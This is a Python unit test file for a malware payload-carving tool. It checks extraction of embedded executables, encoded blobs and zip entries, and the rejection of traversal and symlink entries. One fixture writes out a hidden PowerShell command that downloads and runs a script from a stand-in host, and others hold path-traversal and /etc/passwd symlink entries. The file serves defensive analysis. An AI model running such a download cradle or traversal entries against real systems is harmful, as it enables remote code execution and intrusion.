import base64
import hashlib
import io
import os
import stat
import struct
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from carve import analyze_carved, carve_payloads


def make_pe(section_payload: bytes = b"\x90" * 64) -> bytes:
    """Minimal valid PE32+ with one .text section."""
    e_lfanew = 64
    size_optional = 240
    section_table = e_lfanew + 4 + 20 + size_optional
    raw_ptr = section_table + 40
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, e_lfanew)
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, size_optional, 0)
    optional = bytearray(size_optional)
    struct.pack_into("<H", optional, 0, 0x20B)
    section = bytearray(40)
    section[0:5] = b".text"
    struct.pack_into("<IIII", section, 8, len(section_payload), 0x1000,
                     len(section_payload), raw_ptr)
    return (bytes(dos) + b"PE\x00\x00" + coff + bytes(optional)
            + bytes(section) + section_payload)


def make_zip(entries: dict) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, payload in entries.items():
            archive.writestr(name, payload)
    return buffer.getvalue()


class EmbeddedPeTests(unittest.TestCase):
    def test_embedded_pe_carved_with_hash_and_readonly(self):
        pe = make_pe()
        data = b"JUNKJUNK" + pe + b"TRAILING-OVERLAY-JUNK"
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            self.assertEqual(len(carved), 1)
            entry = carved[0]
            self.assertEqual(entry["kind"], "embedded_pe")
            self.assertEqual(entry["offset"], 8)
            # Section-computed end: trailing overlay is excluded.
            self.assertEqual(entry["size"], len(pe))
            self.assertEqual(entry["sha256"],
                             hashlib.sha256(pe).hexdigest())
            path = Path(entry["path"])
            self.assertEqual(path.name, "carved-1-embedded_pe.bin")
            self.assertEqual(path.read_bytes(), pe)
            self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o444)

    def test_pe_at_offset_zero_is_not_carved(self):
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(carve_payloads(make_pe(), Path(tmp)), [])

    def test_fake_mz_without_pe_signature_ignored(self):
        data = b"xx" + b"MZ" + b"\x00" * 200
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(carve_payloads(data, Path(tmp)), [])


class EncodedBlobTests(unittest.TestCase):
    def test_base64_pe_decoded_and_carved(self):
        pe = make_pe(b"A" * 256)
        blob = base64.b64encode(pe)
        self.assertGreaterEqual(len(blob), 200)
        data = b"payload = '" + blob + b"';\n"
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            kinds = [c["kind"] for c in carved]
            self.assertIn("base64", kinds)
            entry = carved[kinds.index("base64")]
            self.assertEqual(Path(entry["path"]).read_bytes(), pe)
            self.assertEqual(entry["sha256"],
                             hashlib.sha256(pe).hexdigest())

    def test_base64_powershell_script_kept_benign_text_dropped(self):
        script = (b"powershell -WindowStyle Hidden -Command "
                  b"Invoke-Expression (New-Object Net.WebClient)."
                  b"DownloadString('http://bad.example/x')  " * 3)
        benign = b"The quick brown fox jumps over the lazy dog. " * 10
        data = (base64.b64encode(script) + b"\n"
                + base64.b64encode(benign) + b"\n")
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            self.assertEqual(len(carved), 1)
            self.assertEqual(carved[0]["kind"], "base64")
            self.assertIn(b"powershell",
                          Path(carved[0]["path"]).read_bytes())

    def test_hex_pe_decoded_and_carved(self):
        pe = make_pe(b"B" * 128)
        data = b"data: " + pe.hex().encode() + b"\n"
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            self.assertEqual([c["kind"] for c in carved], ["hex"])
            self.assertEqual(Path(carved[0]["path"]).read_bytes(), pe)


class ZipTests(unittest.TestCase):
    def test_zip_entries_extracted_with_neutral_names(self):
        data = make_zip({"evil.exe": make_pe(), "readme.txt": b"hello"})
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            self.assertEqual(len(carved), 2)
            for entry in carved:
                self.assertEqual(entry["kind"], "zip_entry")
                self.assertTrue(entry["path"].endswith(".bin"))
                self.assertNotIn("evil", Path(entry["path"]).name)
            notes = " ".join(c["note"] for c in carved)
            self.assertIn("evil.exe", notes)

    def test_zip_traversal_and_absolute_entries_rejected(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr("../escape.txt", b"escape")
            archive.writestr("/abs/path.txt", b"abs")
            archive.writestr("C:\\windows\\evil.txt", b"drive")
            archive.writestr("good.txt", b"good")
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(buffer.getvalue(), Path(tmp))
            self.assertEqual(len(carved), 1)
            self.assertIn("good.txt", carved[0]["note"])
            self.assertFalse((Path(tmp).parent / "escape.txt").exists())

    def test_zip_symlink_entry_rejected(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            info = zipfile.ZipInfo("link.txt")
            info.create_system = 3
            info.external_attr = 0o120777 << 16
            archive.writestr(info, b"/etc/passwd")
            archive.writestr("real.txt", b"real")
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(buffer.getvalue(), Path(tmp))
            self.assertEqual(len(carved), 1)
            self.assertIn("real.txt", carved[0]["note"])

    def test_nested_zip_followed_one_level(self):
        inner = make_zip({"inner.txt": b"inner payload"})
        data = make_zip({"outer.zip": inner})
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            notes = [c["note"] for c in carved]
            self.assertTrue(any("outer.zip" in n for n in notes))
            self.assertTrue(any("inner.txt" in n for n in notes))


class CapAndSafetyTests(unittest.TestCase):
    def test_max_payloads_cap(self):
        data = make_zip({f"f{i}.txt": f"payload {i}".encode()
                         for i in range(10)})
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp), max_payloads=3)
            self.assertEqual(len(carved), 3)

    def test_max_total_bytes_cap_skips_oversized(self):
        pe = make_pe(b"C" * 4096)
        data = b"JUNK" + pe
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp), max_total_bytes=100)
            self.assertEqual(carved, [])

    def test_benign_data_carves_nothing(self):
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(
                carve_payloads(b"just some plain text, nothing here",
                               Path(tmp)), [])
            self.assertEqual(carve_payloads(b"", Path(tmp)), [])
            self.assertEqual(carve_payloads(None, Path(tmp)), [])  # type: ignore[arg-type]

    def test_malformed_data_never_raises(self):
        with tempfile.TemporaryDirectory() as tmp:
            for blob in (b"PK\x03\x04" + b"\xff" * 100,
                         b"MZ" * 500, bytes(range(256)) * 4):
                self.assertIsInstance(carve_payloads(blob, Path(tmp)), list)

    def test_symlinked_out_dir_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            real = Path(tmp) / "real"
            real.mkdir()
            link = Path(tmp) / "link"
            try:
                link.symlink_to(real, target_is_directory=True)
            except (OSError, NotImplementedError):
                self.skipTest("symlinks unavailable")
            with self.assertRaises(ValueError):
                carve_payloads(b"JUNK" + make_pe(), link)

    def test_duplicate_payload_carved_once(self):
        pe = make_pe()
        data = b"JUNK" + pe + b"MOREJUNK" + pe
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(data, Path(tmp))
            self.assertEqual(len(carved), 1)


class AnalyzeCarvedTests(unittest.TestCase):
    def test_analyze_with_fake_detection_module(self):
        class FakeDetection:
            @staticmethod
            def analyze_sample(data, file_name):
                return {"findings": [
                    {"rule_id": "low_rule", "severity": "low", "score": 5},
                    {"rule_id": "crit_rule", "severity": "critical",
                     "score": 50},
                ]}

        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(b"JUNK" + make_pe(), Path(tmp))
            analyzed = analyze_carved(carved, detection_module=FakeDetection)
            self.assertEqual(analyzed[0]["findings_count"], 2)
            self.assertEqual(analyzed[0]["top_rules"][0], "crit_rule")
            self.assertNotIn("findings_count", carved[0])  # input untouched

    def test_analyze_with_real_detection_module(self):
        with tempfile.TemporaryDirectory() as tmp:
            carved = carve_payloads(b"JUNK" + make_pe(), Path(tmp))
            analyzed = analyze_carved(carved)
            self.assertEqual(len(analyzed), 1)
            self.assertIn("findings_count", analyzed[0])
            self.assertIn("top_rules", analyzed[0])


if __name__ == "__main__":
    unittest.main()
